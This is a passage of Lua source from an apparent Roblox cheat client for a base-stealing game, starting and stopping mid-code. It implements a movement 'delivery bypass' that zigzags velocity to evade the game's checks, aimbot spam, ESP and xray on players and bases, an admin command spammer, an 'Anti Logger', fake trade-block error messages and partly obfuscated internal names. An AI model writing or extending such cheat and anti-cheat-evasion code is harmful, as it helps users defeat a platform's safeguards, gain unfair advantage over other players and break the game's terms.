          if actions.isGiantPotionActive() and settings.speed and settings.giantOn then
            baseSpeed = settings.giantSpeedValue
          elseif settings.speed and settings.stealOn then
            baseSpeed = actions.getStealingSpeed()
          else
            baseSpeed = deliveryBypassOriginalSpeed or humanoid.WalkSpeed
          end

          local targetSpeed
          if useSlow then
            targetSpeed = math.max(1, baseSpeed - 5)
            humanoid.WalkSpeed = targetSpeed
          else
            if deliveryBypassOriginalSpeed and humanoid.WalkSpeed ~= deliveryBypassOriginalSpeed then
              humanoid.WalkSpeed = deliveryBypassOriginalSpeed
            end
            targetSpeed = baseSpeed
          end

          local moveDirection = humanoid.MoveDirection
          local velocity = root.AssemblyLinearVelocity
          if moveDirection.Magnitude > 0.05 then
            local forward = Vector3.new(moveDirection.X, 0, moveDirection.Z).Unit
            if useShake then
              local right = Vector3.new(-forward.Z, 0, forward.X)
              local now = os.clock()
              local flipInterval = baseSpeed >= 33 and 0.04 or 0.05
              if now - deliveryBypassLastFlip >= flipInterval then
                deliveryBypassLastFlip = now
                deliveryBypassSide = -deliveryBypassSide
              end
              local closeToHitbox = hitboxDist <= 22
              local sideRatio
              if closeToHitbox then
                if baseSpeed >= 33 then
                  sideRatio = actions.isGiantPotionActive() and 3.4 or 3.1
                else
                  sideRatio = actions.isGiantPotionActive() and 2.7 or 2.4
                end
              else
                if baseSpeed >= 33 then
                  sideRatio = actions.isGiantPotionActive() and 1.95 or 1.75
                else
                  sideRatio = actions.isGiantPotionActive() and 1.55 or 1.35
                end
              end
              local zigzagDirection = (forward + right * (sideRatio * deliveryBypassSide)).Unit
              root.AssemblyLinearVelocity =
                zigzagDirection * targetSpeed
                + Vector3.new(0, velocity.Y, 0)
            elseif useSlow then
              root.AssemblyLinearVelocity =
                forward * targetSpeed
                + Vector3.new(0, velocity.Y, 0)
            end
          elseif useSlow then
            root.AssemblyLinearVelocity = Vector3.new(0, velocity.Y, 0)
          end
        end

        local function deliveryBypassIsMyPlotPrompt(prompt)
          if not prompt then
            return false
          end
          if actions._cf207 then
            for _, plot in ipairs(actions._cf207()) do
              if plot and plot.Parent and prompt:IsDescendantOf(plot) then
                return true
              end
            end
          end
          if not deliveryBypassMyPlot or not deliveryBypassMyPlot.Parent then
            deliveryBypassFindHitbox()
          end
          return deliveryBypassMyPlot ~= nil
            and deliveryBypassMyPlot.Parent ~= nil
            and prompt:IsDescendantOf(deliveryBypassMyPlot)
        end

        local function deliveryBypassIsEnemyPlotPrompt(prompt)
          if not prompt or not actions.enemyPlotLookup then
            return false
          end
          for _, plot in ipairs(actions.enemyPlotLookup()) do
            if plot and plot.Parent and prompt:IsDescendantOf(plot) then
              return true
            end
          end
          return false
        end

        local function deliveryBypassClassifyPrompt(prompt, player)
          if (player and player ~= localPlayer2) or not prompt then
            return
          end
          local action = prompt.ActionText
          if
            deliveryBypassIsMyPlotPrompt(prompt)
            or action == "Grab"
            or action == "Carry"
            or action == "Move"
            or action == "Pick Up"
          then
            deliveryBypassCarryKind = "own"
            return
          end
          if
            deliveryBypassIsEnemyPlotPrompt(prompt)
            or action == "Steal"
            or prompt.Name == "Steal"
            or prompt:GetAttribute("State") == "Steal"
          then
            deliveryBypassCarryKind = "steal"
          end
        end
        actions.classifyDeliveryPrompt = deliveryBypassClassifyPrompt

        settings.deliveryBypass = false
        trackConnection2(services.ProximityPromptService.PromptButtonHoldBegan:Connect(deliveryBypassClassifyPrompt))
        trackConnection2(services.ProximityPromptService.PromptTriggered:Connect(deliveryBypassClassifyPrompt))
        trackConnection2(localPlayer2:GetAttributeChangedSignal("Stealing"):Connect(function()
          if not localPlayer2:GetAttribute("Stealing") then
            deliveryBypassCarryKind = nil
          end
        end))
        trackConnection2(runService3.RenderStepped:Connect(deliveryBypassStep))
        getAddToggle(v_1278, "Aimbot", "Aimbot"):AddToggle({
          Text = "Auto Spam",
          Cfg = "AimbotSpam",
          Default = settings._5fd1227f8648,
          Callback = function(p_725)
            settings._5fd1227f8648 = p_725
          end,
        })
        v_1278:AddToggle({
          Text = "Auto Destroy Sentry",
          Cfg = "AutoDestroySentry",
          ForceBind = true,
          Default = settings._e0a17647feba,
          Callback = function(p_726)
            settings._e0a17647feba = p_726
            if p_726 and actions._cf305 then
              actions._cf305()
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Auto Destroy Doge",
          Cfg = "AntiAttackDoge",
          ForceBind = true,
          Default = settings.antiAttackDoge,
          Callback = function(p_727)
            settings.antiAttackDoge = p_727
            if p_727 and actions._cf308 then
              actions._cf308()
            end
          end,
        })
        v_1278:AddSection("Protections")
        v_1278:AddToggle({
          Text = "Anti Ragdoll V2",
          Cfg = "AntiRagdoll",
          ForceBind = true,
          Default = settings.antiRagdoll,
          Callback = function(p_733)
            settings.antiRagdoll = p_733
            actions._cf299(p_733)
            if p_733 then
              state2.ragDeep = true
              actions._cf297()
              actions.ragdollCleanup(true)
            else
              actions._cf295()
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Anti WebSling",
          Cfg = "webbypass",
          Default = settings.webbypass,
          Callback = function(p_732)
            settings.webbypass = p_732
            if p_732 and state2.booted and actions._cf303 then
              actions._cf303(localPlayer2.Character)
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Anti Bee",
          Cfg = "AntiBee",
          Default = settings._d9ffa35e1a25,
          Callback = function(p_728)
            settings._d9ffa35e1a25 = p_728
            if actions.effectGuards then
              actions.effectGuards()
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Anti Paintball",
          Cfg = "AntiPaintball",
          Default = settings.antiPaintball,
          Callback = function(p_729)
            settings.antiPaintball = p_729
            if actions.effectGuards then
              actions.effectGuards()
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Anti Boogie Bomb",
          Cfg = "AntiBoogieBomb",
          Default = settings.antiBoogieBomb,
          Callback = function(p_730)
            settings.antiBoogieBomb = p_730
            if actions.effectGuards then
              actions.effectGuards()
            end
          end,
        })
        v_1278:AddToggle({
          Text = "Anti GummyBear",
          Cfg = "AntiGummyBear",
          Default = settings.antiGummyBear,
          Callback = function(p_731)
            settings.antiGummyBear = p_731
            if p_731 and actions._cf302 then
              actions._cf302(localPlayer2.Character)
            end
          end,
        })
        getAddToggle(v_1278, "Anti Admin Panel", "AntiAdminPanel")
        getAddToggle(v_1278, "Anti Body Swap", "AntiBodySwap")
        getAddToggle(v_1278, "Mute Walk Sound", "MuteWalk")
        v_1279:AddSection("Entity & World ESP")
        local v_1374 = getAddToggle(v_1279, "Brainrot ESP", "ESPBrainrot")
        v_1374:AddDropdown({
          Text = "Rarities",
          Multi = true,
          Options = { "OG", "Secret", "Brainrot God", "Mythic", "Legendary", "Epic", "Rare", "Common" },
          Cfg = "ESPRarities",
          Default = settings.eSPRarities,
          Callback = function(p_734)
            settings.eSPRarities = p_734
            actions._cf215()
          end,
        })
        getAddToggle(v_1374, "Boxes", "BrainrotBox")
        v_1374:AddDropdown({
          Text = "Box Mode",
          Options = { "Corner", "2D", "3D", "Triangle", "Circle", "Square", "Star" },
          Cfg = "BrainrotBoxMode",
          Default = settings.brainrotBoxMode,
          Callback = function(p_735)
            settings.brainrotBoxMode = p_735
            if actions.requestEspCapacity then
              actions.requestEspCapacity()
            end
          end,
        })
        getAddToggle(v_1374, "Chams", "BrainrotHighlight")
        getAddToggle(v_1374, "Name", "BrainrotName")
        getAddToggle(v_1374, "Generation", "BrainrotGeneration")
        getAddToggle(v_1374, "Distance", "BrainrotMeters")
        local v_1375 = getAddToggle(v_1279, "Player ESP", "ESPPlayer")
        getAddToggle(v_1375, "Boxes", "PlayerBox")
        v_1375:AddDropdown({
          Text = "Box Mode",
          Options = { "Corner", "2D", "3D", "Triangle", "Circle", "Square", "Star" },
          Cfg = "BoxMode",
          Default = settings.boxMode,
          Callback = function(p_736)
            settings.boxMode = p_736
            if actions.requestEspCapacity then
              actions.requestEspCapacity()
            end
          end,
        })
        v_1375:AddToggle({
          Text = "Chams",
          Cfg = "PlayerChams",
          Default = settings.playerChams,
          Callback = function(p_737)
            settings.playerChams = p_737
            if actions._cf324 then
              actions._cf324(p_737)
            end
          end,
        })
        getAddToggle(v_1375, "Name", "PlayerName")
        getAddToggle(v_1375, "Use Display Name", "UseDisplay")
        getAddToggle(v_1375, "Distance", "PlayerMeters")
        getAddToggle(v_1375, "Stealing Tag", "PlayerStealing")
        getAddToggle(v_1375, "Invisible Tag", "PlayerInvis")
        local v_1376 = v_1375:AddToggle({
          Text = "Footstep ESP",
          Desc = "Grounded moving opponents leave fading footprints",
          Cfg = "FootstepESP",
          Default = settings.footstepESP,
          Callback = function(p_738)
            settings.footstepESP = p_738
            if not p_738 then
              actions._cf312()
            end
          end,
        })
        v_1376:AddSlider({
          Text = "Lifetime (seconds)",
          Min = 1,
          Max = 8,
          Decimals = 1,
          Cfg = "FootstepLifetime",
          Default = settings.footstepLifetime,
          Callback = function(p_739)
            settings.footstepLifetime = p_739
          end,
        })
        v_1376:AddButton({
          Text = "Footstep Color",
          Callback = function()
            local v_1377 = settings.footstepColor
            openColorPicker(Color3.fromRGB(v_1377[1], v_1377[2], v_1377[3]), function(p_740)
              settings.footstepColor = fn_86(p_740)
              if persistState then
                persistState()
              end
            end)
          end,
        })
        local v_1378 = getAddToggle(v_1375, "Icons", "PlayerAttrs")
        getAddToggle(v_1378, "Admin", "IconAdmin")
        getAddToggle(v_1378, "Giant Potion", "IconGiant")
        getAddToggle(v_1378, "Flash Teleport", "IconFlash")
        local function fn_506()
          actions.xraySetup(settings.baseESP and settings.baseXray)
        end
        local v_1379 = v_1279:AddToggle({
          Text = "Base ESP",
          Cfg = "BaseESP",
          Default = settings.baseESP,
          Callback = function(p_741)
            settings.baseESP = p_741
            fn_506()
            if actions.allowedESP_bdO then
              actions.allowedESP_bdO()
            end
            if state2.timerRestructure then
              state2.timerRestructure()
            end
          end,
        })
        v_1379:AddToggle({
          Text = "Xray",
          Cfg = "BaseXray",
          Default = settings.baseXray,
          Callback = function(p_742)
            settings.baseXray = p_742
            fn_506()
          end,
        })
        v_1379:AddSlider({
          Text = "Xray Transparency",
          Min = 0,
          Max = 1,
          Cfg = "BaseXrayTransparency",
          Default = settings.baseXrayTransparency,
          Decimals = 2,
          Callback = function(p_743)
            settings.baseXrayTransparency = p_743
            actions._cf330(p_743)
          end,
        })
        v_1379:AddToggle({
          Text = "Allowed",
          Cfg = "AllowedESP",
          Default = settings.allowedESP,
          Callback = function(p_744)
            settings.allowedESP = p_744
            if actions.allowedESP_bdO then
              actions.allowedESP_bdO()
            end
          end,
        })
        local function fn_507()
          if state2.timerRestructure then
            state2.timerRestructure()
          end
        end
        local v_1380 = v_1379:AddToggle({
          Text = "Timer",
          Cfg = "BaseTimerESP",
          Default = settings.baseTimerESP,
          Callback = function(p_745)
            settings.baseTimerESP = p_745
            fn_507()
          end,
        })
        v_1380:AddToggle({
          Text = "Repeat On Every Floor",
          Cfg = "BaseTimerEveryFloor",
          Default = settings._24102418f5a7,
          Callback = function(p_746)
            settings._24102418f5a7 = p_746
            fn_507()
          end,
        })
        v_1380:AddToggle({
          Text = "Screen HUD",
          Cfg = "BaseTimerHUD",
          Default = settings._98af604c9cf5,
          Callback = function(p_747)
            settings._98af604c9cf5 = p_747
            if state2.timerHudPush then
              state2.timerHudPush()
            end
          end,
        })
        getAddToggle(v_1379, "Delivery", "DeliveryESP")
        if settings.baseESP and settings.baseXray then
          task.spawn(fn_506)
        end
        if settings.baseESP and settings.allowedESP then
          task.spawn(function()
            task.wait(0.5)
            actions.allowedESP_bdO()
          end)
        end
        local v_1381 = v_1279:AddToggle({
          Text = "Misc ESP",
          Cfg = "MiscESP",
          Default = settings.miscESP,
          Callback = function(p_748)
            settings.miscESP = p_748
            if not p_748 then
              if actions._cf310 then
                actions._cf310()
              end
              if actions._cf325 then
                actions._cf325()
              end
            end
          end,
        })
        v_1381:AddToggle({
          Text = "Bullet Tracers",
          Cfg = "BulletTracers",
          Default = settings.bulletTracers,
          Callback = function(p_749)
            settings.bulletTracers = p_749
            if not p_749 and actions._cf310 then
              actions._cf310()
            end
          end,
        })
        v_1381:AddToggle({
          Text = "Server Position",
          Cfg = "ServerPosCham",
          Default = settings.serverPosCham,
          Callback = function(p_750)
            settings.serverPosCham = p_750
            if not p_750 and actions._cf325 then
              actions._cf325()
            end
          end,
        })
        v_1381:AddToggle({
          Text = "Self Chams",
          Cfg = "SelfChams",
          Default = settings.selfChams,
          Callback = function(p_751)
            settings.selfChams = p_751
            if actions._cf323 then
              actions._cf323(p_751)
            end
          end,
        })
        getAddToggle(v_1381, "Clone ESP", "CloneESP")
        getAddToggle(v_1381, "Mine ESP", "MineESP")
        local v_1382 = v_1279:AddToggle({
          Text = "Pub Method",
          Cfg = "PubMethod",
          Default = settings.pubMethod,
          Callback = function(p_752)
            settings.pubMethod = p_752
            if p_752 then
              settings.pubSlotESP = true
            end
            actions.setPublicSlotEsp(p_752)
          end,
        })
        getAddToggle(v_1382, "Slot ESP", "PubSlotESP")
        getAddToggle(v_1382, "Next Base ESP", "PubNextBaseESP")
        if settings.pubMethod then
          task.spawn(function()
            do
              actions.setPublicSlotEsp(true)
              return
            end
          end)
        end
        v_1279:AddSection("Camera & Radar")
        local v_1383 = v_1279:AddToggle({
          Text = "Custom FOV/Stretch",
          Cfg = "FOVEnabled",
          Default = settings.fOVEnabled,
          Callback = function(p_753)
            settings.fOVEnabled = p_753
            if not p_753 then
              actions._cf345()
            end
          end,
        })
        v_1383:AddSlider({
          Text = "FOV",
          Min = 30,
          Max = 90,
          Cfg = "FOV",
          Default = settings.fOV,
          Decimals = 1,
          Callback = function(p_754)
            settings.fOV = p_754
          end,
        })
        v_1383:AddSlider({
          Text = "Stretch",
          Min = 0.1,
          Max = 1,
          Cfg = "StretchValue",
          Default = settings.stretchValue,
          Decimals = 2,
          Callback = function(p_755)
            settings.stretchValue = p_755
          end,
        })
        v_1279:AddToggle({
          Text = "Minimap Radar",
          Desc = "Circular top-down radar of the game map with player avatars. Drag to move, press M to hide/show.",
          Cfg = "Minimap",
          Default = settings.minimap,
          Callback = function(enabled)
            actions.setMinimap(enabled)
          end,
        })
        v_1280:AddSection("Auto Defense")
        local v_1384 = v_1280:AddWindowToggle({ Text = "Auto Defense", NoBind = true })
        getAddToggle(v_1384, "Enabled", "AutoDefense")
        local v_1385 = getAddToggle(v_1384, "Safety Kick", "SafetyKick", nil, true)
        getAddToggle(v_1385, "Kick If No Cmds", "KickNoCmds")
        getAddToggle(v_1385, "Leave After Balloon", "LeaveAfterBalloon")
        getAddToggle(v_1385, "Kick 3rd Player", "KickThirdPlayer")
        local v_1386 = v_1384:AddWindowToggle({ Text = "Settings", NoBind = true })
        v_1386:AddDropdown({
          Text = "Single Cmds 1",
          Multi = true,
          Options = tbl_61,
          Cfg = "DefCmds1",
          Default = settings.defCmds1,
          Callback = function(p_756)
            settings.defCmds1 = p_756
          end,
        })
        v_1386:AddDropdown({
          Text = "Single Cmds 2",
          Multi = true,
          Options = tbl_61,
          Cfg = "DefCmds2",
          Default = settings.defCmds2,
          Callback = function(p_757)
            settings.defCmds2 = p_757
          end,
        })
        v_1386:AddDropdown({
          Text = "Multi Cmds 1",
          Multi = true,
          Options = tbl_61,
          Cfg = "DefMulti1",
          Default = settings.defMulti1,
          Callback = function(p_758)
            settings.defMulti1 = p_758
          end,
        })
        v_1386:AddDropdown({
          Text = "Multi Cmds 2",
          Multi = true,
          Options = tbl_61,
          Cfg = "DefMulti2",
          Default = settings.defMulti2,
          Callback = function(p_759)
            settings.defMulti2 = p_759
          end,
        })
        v_1386:AddDropdown({
          Text = "Intruder Cmds",
          Multi = true,
          Options = tbl_61,
          Cfg = "IntruderCmds",
          Default = settings.intruderCmds,
          Callback = function(p_760)
            settings.intruderCmds = p_760
          end,
        })
        getAddToggle(v_1384, "Anti Intruder", "AntiIntruder")
        getAddToggle(v_1280, "Intruder Alarm", "IntruderAlarm")
        v_1280:AddSection("Admin Tools")
        v_1298 = v_1280:AddToggle({
          Text = "Admin Panel",
          Cfg = "AdminPanelOpen",
          Default = settings.adminPanelOpen,
          Callback = function(p_761)
            settings.adminPanelOpen = p_761
            if v_1296 then
              setVisible(v_1296, p_761)
            end
          end,
        })
        v_1299 = v_1280:AddToggle({
          Text = "Admin Spammer",
          Cfg = "AdminSpammerOpen",
          Default = settings.adminSpammerOpen,
          Callback = function(p_762)
            settings.adminSpammerOpen = p_762
            if v_1297 then
              setVisible(v_1297, p_762)
            end
          end,
        })
        state2.cmdCdToggle = v_1280:AddToggle({
          Text = "Command Cooldowns",
          Cfg = "CmdCooldownsOpen",
          Default = settings.cmdCooldownsOpen,
          Callback = function(p_763)
            settings.cmdCooldownsOpen = p_763
            if state2.cmdCdWin then
              setVisible(state2.cmdCdWin, p_763)
            end
          end,
        })
        v_1280:AddToggle({
          Text = "Hide AP Icon",
          Cfg = "HideAP",
          Default = settings.hideAP,
          Callback = function(p_770)
            actions._cf349(p_770)
          end,
        })
        local pnl_58 = makeUI("Frame", {
          AnchorPoint = Vector2.new(0.5, 1),
          Position = UDim2.new(0.5, 0, 0.9, 0),
          Size = UDim2.new(1, 0, 0, 80),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          ZIndex = 999,
          Visible = false,
          Parent = carbonGui,
        })
        local lbl_16 = makeUI("TextLabel", {
          Size = UDim2.fromScale(1, 1),
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = "",
          TextColor3 = Color3.fromRGB(255, 70, 70),
          TextSize = 38,
          ZIndex = 999,
          TextXAlignment = Enum.TextXAlignment.Center,
          TextYAlignment = Enum.TextYAlignment.Center,
          TextStrokeColor3 = Color3.fromRGB(0, 0, 0),
          TextStrokeTransparency = 0.35,
          Parent = pnl_58,
        })
        lbl_16:SetAttribute("NoCustomFont", true)
        local v_1387 = utf8.char(128680)
        state2.intruderPush = function()
          if not settings.intruderAlarm then
            if pnl_58.Visible then
              setVisible(pnl_58, false)
            end
            return
          end
          local num_118 = 0
          for k_81 in pairs(state2.inBase) do
            num_118 += 1
          end
          if 0 < num_118 then
            local v_1388 = v_1387
              .. " "
              .. num_118
              .. (num_118 == 1 and " player in your base " or " players in your base ")
              .. v_1387
            if lbl_16.Text ~= v_1388 then
              lbl_16.Text = v_1388
            end
            if not pnl_58.Visible then
              setVisible(pnl_58, true)
            end
          elseif pnl_58.Visible then
            setVisible(pnl_58, false)
          end
        end
        task.spawn(function()
          while running2 do
            task.wait(0.5)
            state2.intruderPush()
          end
        end)
        v_1276:AddSection("Interface")
        local leftControl = Enum.KeyCode.LeftControl
        local function fn_508()
          leftControl = keyCodes[settings.menuKey] or leftControl
        end
        fn_508()
        v_1276:AddKeybind({
          Text = "Menu Keybind",
          Default = leftControl,
          Changed = function(p_764)
            settings.menuKey = p_764.Name
          end,
        })
        if not userInputService3.TouchEnabled then
          local function fn_510()
            local rightControl = Enum.KeyCode.RightControl
            local function fn_509()
              rightControl = keyCodes[settings.quickHideKey] or rightControl
            end
            fn_509()
            return rightControl
          end
          v_1276:AddKeybind({
            Text = "Hide Keybind",
            Default = fn_510(),
            Changed = function(p_765)
              settings.quickHideKey = p_765.Name
            end,
            Callback = function()
              actions.setQuickHide(not settings.quickHide)
            end,
          })
        end
        v_1276:AddDropdown({
          Text = "Tab Layout",
          Cfg = "TabLayout",
          Options = { "Side", "Top" },
          Default = "Side",
          Callback = function(layoutMode)
            if v_1214 and v_1214.SetTabLayout then
              v_1214:SetTabLayout(layoutMode)
            end
          end,
        })
        v_1276:AddSection("Performance & Safety")
        v_1276:AddToggle({
          Text = "Quick Grab",
          Cfg = "QuickGrab",
          Default = settings.quickGrab,
          Callback = function(p_768)
            actions.setAutoGrab(p_768)
          end,
        })
        v_1276:AddToggle({
          Text = "FPS Optimizer",
          Desc = "Reversible; keeps clothing, textures and animations",
          Cfg = "FPSBoost",
          Default = settings.fPSBoost,
          Callback = actions.setFpsBoost,
        })
        v_1276:AddToggle({
          Text = "Anti Logger",
          Cfg = "AntiLogger",
          Default = settings.antiLogger,
          Callback = function(p_769)
            actions._cf285(p_769)
          end,
        })
        v_1276:AddSection("Trade Blockers")
        v_1276
          :AddToggle({
            Text = "Region Trade Block",
            Cfg = "FakeTradeBlock",
            Default = settings.fakeTradeBlock,
            Callback = function(p_771)
              settings.fakeTradeBlock = p_771
              actions._cf353(p_771)
            end,
          })
          :AddTextbox({
            Text = "Error",
            Cfg = "FakeTradeMsg",
            Default = settings.fakeTradeMsg,
            Callback = function(p_772)
              settings.fakeTradeMsg = p_772
            end,
          })
        v_1276
          :AddToggle({
            Text = "Trading Plaza Block",
            Cfg = "TradingPlazaBlock",
            Default = settings.tradingPlazaBlock,
            Callback = function(p_773)
              settings.tradingPlazaBlock = p_773
              actions._cf354(p_773)
            end,
          })
          :AddTextbox({
            Text = "Error",
            Cfg = "FakeTradeMsg2",
            Default = settings.fakeTradeMsg2,
            Callback = function(p_774)
              settings.fakeTradeMsg2 = p_774
            end,
          })
        v_1276
          :AddToggle({
            Text = "Region Trade Block V2",
            Cfg = "TradeListBlock",
            Default = settings.tradeListBlock,
            Callback = function(p_775)
              settings.tradeListBlock = p_775
              actions._cf356(p_775)
            end,
          })
          :AddTextbox({
            Text = "Error",
            Cfg = "TradeListMsg",
            Default = settings.tradeListMsg,
            Callback = function(p_776)
              settings.tradeListMsg = p_776
              if settings.tradeListBlock then
                actions._cf356(true)
              end
            end,
          })
        v_1276:AddSection("System")
        local v_1389 = nil
        local flag_100 = false
        v_1389 = v_1276:AddButton({
          Text = "Reset Config",
          Callback = function()
            if not flag_100 then
              flag_100 = true
              v_1389:Set("Reset Config  (click again)")
              task.delay(3, function()
                if flag_100 then
                  flag_100 = false
                  v_1389:Set("Reset Config")
                end
              end)
              return
            end
            flag_100 = false
            v_1389:Set("Resetting...")
            config2.resetActive()
            actions._cf276()
          end,
        })
      end)
      if settings.fakeTradeBlock then
        task.defer(function()
          actions._cf353(true)
        end)
      end
      if settings.tradingPlazaBlock then
        task.defer(function()
          actions._cf354(true)
        end)
      end
      if settings.tradeListBlock then
        task.defer(function()
          actions._cf356(true)
        end)
      end
      if settings.quickGrab then
        task.defer(function()
          actions.setAutoGrab(true)
        end)
      end
      if settings.hideAP then
        task.defer(function()
          actions._cf349(true)
        end)
      end
      if settings.quickHide then
        task.defer(function()
          actions.setQuickHide(true)
        end)
      end
      if settings.lockGUI then
        task.defer(function()
          actions.setGuiLocked(true)
        end)
      end
      if settings.fPSBoost or settings.extremeFPSBoost then
        task.defer(function()
          actions.setFpsBoost(settings.fPSBoost)
        end)
      end
      if settings.minimap then
        task.defer(function()
          actions.setMinimap(true)
        end)
      end
      if settings.infJump then
        fn_202(true)
      end
      if settings.antiRagdoll then
        task.defer(function()
          actions._cf299(true)
          actions._cf297()
        end)
      end
      if settings.antiLogger then
        actions._cf285(true)
      end
      trackConnection2(services.CoreGui.DescendantAdded:Connect(function(p_777)
        if p_777.Name == "LeaveGameText" then
          localPlayer2:Kick("autokicked - bye")
          services.GuiService:ClearError()
        end
      end))
      local function fn_511(p_778, p_779)
        local pnl_59 = makeUI("Frame", {
          AnchorPoint = Vector2.new(0.5, 0.5),
          Position = UDim2.fromScale(0.66, 0.5),
          Size = UDim2.new(0, p_779, 0, 320),
          BorderSizePixel = 0,
          Visible = false,
          Parent = v_1215,
          ZIndex = 15,
        })
        bindColor(pnl_59, "BackgroundColor3", "Base")
        roundCorners(pnl_59, CarbonTheme.Corner)
        addBorder(pnl_59, 1.3, true)
        local v_1390 = makeHeaderBar(pnl_59, 34)
        addPadding(v_1390, 10, 8, 0, 0)
        local hdrAccent = makeUI("Frame", {
          AnchorPoint = Vector2.new(0, 0.5),
          Position = UDim2.new(0, 0, 0.5, 0),
          Size = UDim2.fromOffset(3, 14),
          BorderSizePixel = 0,
          Parent = v_1390,
        })
        bindColor(hdrAccent, "BackgroundColor3", "Accent2")
        roundCorners(hdrAccent, 999)
        styleAccentText(makeUI("TextLabel", {
          BackgroundTransparency = 1,
          Position = UDim2.fromOffset(8, 0),
          Size = UDim2.new(1, -60, 1, 0),
          Font = CarbonTheme.FontBold,
          Text = p_778,
          TextColor3 = CarbonTheme.Text,
          TextSize = 12,
          TextXAlignment = Enum.TextXAlignment.Left,
          TextTruncate = Enum.TextTruncate.AtEnd,
          Parent = v_1390,
        }))
        bindColor(makeUI("Frame", {
          Position = UDim2.fromOffset(0, 34),
          Size = UDim2.new(1, 0, 0, 1),
          BorderSizePixel = 0,
          Parent = pnl_59,
        }), "BackgroundColor3", "Stroke")
        local subCloseBtn = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 0.5),
          Position = UDim2.new(1, 0, 0.5, 0),
          Size = UDim2.new(0, 22, 0, 20),
          Font = CarbonTheme.FontBold,
          Text = "x",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 12,
          AutoButtonColor = false,
          BorderSizePixel = 0,
          Parent = v_1390,
        })
        bindColor(subCloseBtn, "BackgroundColor3", "Inset")
        bindColor(subCloseBtn, "TextColor3", "SubText")
        roundCorners(subCloseBtn, 7)
        addBorder(subCloseBtn)
        trackConnection2(subCloseBtn.MouseButton1Click:Connect(function()
          setVisible(pnl_59, false)
        end))
        local flag_101 = false
        local size14 = nil
        local btn_26 = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 0.5),
          Position = UDim2.new(1, -26, 0.5, 0),
          Size = UDim2.new(0, 22, 0, 20),
          Font = CarbonTheme.FontBold,
          Text = "-",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 13,
          AutoButtonColor = false,
          BorderSizePixel = 0,
          Parent = v_1390,
        })
        bindColor(btn_26, "BackgroundColor3", "Inset")
        bindColor(btn_26, "TextColor3", "SubText")
        roundCorners(btn_26, 7)
        addBorder(btn_26)
        trackConnection2(btn_26.MouseButton1Click:Connect(function()
          flag_101 = not flag_101
          if flag_101 then
            size14 = pnl_59.Size
            pnl_59:SetAttribute("CarbonHubFullH", size14.Y.Offset)
            for _, el_263 in ipairs(pnl_59:GetChildren()) do
              if el_263 ~= v_1390 and el_263:IsA("GuiObject") then
                el_263.Visible = false
              end
            end
            animate(
              pnl_59,
              0.2,
              { Size = UDim2.new(size14.X.Scale, size14.X.Offset, 0, 35) },
              Enum.EasingStyle.Quart
            )
            btn_26.Text = "+"
          else
            pnl_59:SetAttribute("CarbonHubFullH", nil)
            animate(pnl_59, 0.2, { Size = size14 or pnl_59.Size }, Enum.EasingStyle.Quart).Completed:Connect(
              function()
                if not flag_101 then
                  for _, el_264 in ipairs(pnl_59:GetChildren()) do
                    if el_264 ~= v_1390 and el_264:IsA("GuiObject") then
                      el_264.Visible = true
                    end
                  end
                end
              end
            )
            btn_26.Text = "-"
          end
        end))
        makeDraggable(pnl_59, v_1390)
        tbl_36[p_778] = pnl_59
        fn_101(pnl_59, tbl_35[p_778])
        CarbonUI:SetMinSize(pnl_59, 200, 120)
        local scr_4 = makeUI("ScrollingFrame", {
          Position = UDim2.new(0, 0, 0, 35),
          Size = UDim2.new(1, 0, 1, -39),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          ScrollBarThickness = 3,
          CanvasSize = UDim2.new(),
          AutomaticCanvasSize = Enum.AutomaticSize.Y,
          ScrollingDirection = Enum.ScrollingDirection.Y,
          Parent = pnl_59,
        })
        bindColor(scr_4, "ScrollBarImageColor3", "Accent2")
        local pnl_60 = makeUI("Frame", {
          Size = UDim2.new(1, 0, 0, 0),
          AutomaticSize = Enum.AutomaticSize.Y,
          BackgroundTransparency = 1,
          Parent = scr_4,
        })
        makeUI(
          "UIListLayout",
          { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder, Parent = pnl_60 }
        )
        addPadding(pnl_60, 8, 8, 8, 8)
        local btn_27 = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, -4, 1, -4),
          Size = UDim2.fromOffset(14, 14),
          BackgroundTransparency = 1,
          Text = "",
          ZIndex = 6,
          Parent = pnl_59,
        })
        local pnl_61 = makeUI("Frame", {
          AnchorPoint = Vector2.new(0.5, 0.5),
          Position = UDim2.fromOffset(7, 7),
          Size = UDim2.fromOffset(9, 2),
          Rotation = -45,
          BorderSizePixel = 0,
          Parent = btn_27,
        })
        bindColor(pnl_61, "BackgroundColor3", "SubText")
        roundCorners(pnl_61, 999)
        local pnl_62 = makeUI("Frame", {
          AnchorPoint = Vector2.new(0.5, 0.5),
          Position = UDim2.fromOffset(10, 10),
          Size = UDim2.fromOffset(5, 2),
          Rotation = -45,
          BorderSizePixel = 0,
          Parent = btn_27,
        })
        bindColor(pnl_62, "BackgroundColor3", "SubText")
        roundCorners(pnl_62, 999)
        local v_1391 = nil
        local position52 = nil
        local absoluteSize9 = nil
        local position53 = nil
        trackConnection2(btn_27.InputBegan:Connect(function(input19)
          if v_1391 then
            return
          end
          if
            input19.UserInputType == Enum.UserInputType.MouseButton1
            or input19.UserInputType == Enum.UserInputType.Touch
          then
            v_1391 = input19
            position52 = input19.Position
            absoluteSize9 = pnl_59.AbsoluteSize
            position53 = pnl_59.Position
          end
        end))
        trackConnection2(userInputService3.InputEnded:Connect(function(p_780)
          if p_780 ~= v_1391 then
            return
          end
          v_1391 = nil
          if persistState then
            persistState()
          end
        end))
        trackConnection2(userInputService3.InputChanged:Connect(function(input20)
          if not v_1391 then
            return
          end
          if
            not (
              input20 == v_1391
              or v_1391.UserInputType == Enum.UserInputType.MouseButton1
                and input20.UserInputType == Enum.UserInputType.MouseMovement
            )
          then
            return
          end
          local scale7 = uiScale.Scale
          if scale7 <= 0 then
            scale7 = 1
          end
          local v_1392 = getViewport()
          local v_1393 = input20.Position - position52
